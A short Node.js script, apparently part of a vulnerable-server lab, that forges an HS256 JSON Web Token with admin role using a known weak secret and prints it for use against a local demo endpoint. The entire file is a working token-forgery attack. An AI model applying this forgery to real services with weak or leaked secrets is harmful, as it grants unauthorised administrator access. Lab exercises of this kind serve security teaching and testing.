// Forge a HS256 token using the known weak secret used in the vulnerable lab

const jwt = require("jsonwebtoken");

const WEAK = "weak-secret"; // matches vuln-server.js demo secret
const payload = {
  sub: "attacker",
  role: "admin",
};

const opts = {
  algorithm: "HS256",
  expiresIn: "7d",
};

try {
  const token = jwt.sign(payload, WEAK, opts);
  console.log("\n=== Forged token (using weak secret) ===\n");
  console.log(token);
  console.log(
    "\nUse this token in Authorization: Bearer <token> to test the vulnerable server (http://localhost:1234/admin)\n"
  );
} catch (e) {
  console.error("Error forging token:", e.message);
  process.exit(1);
}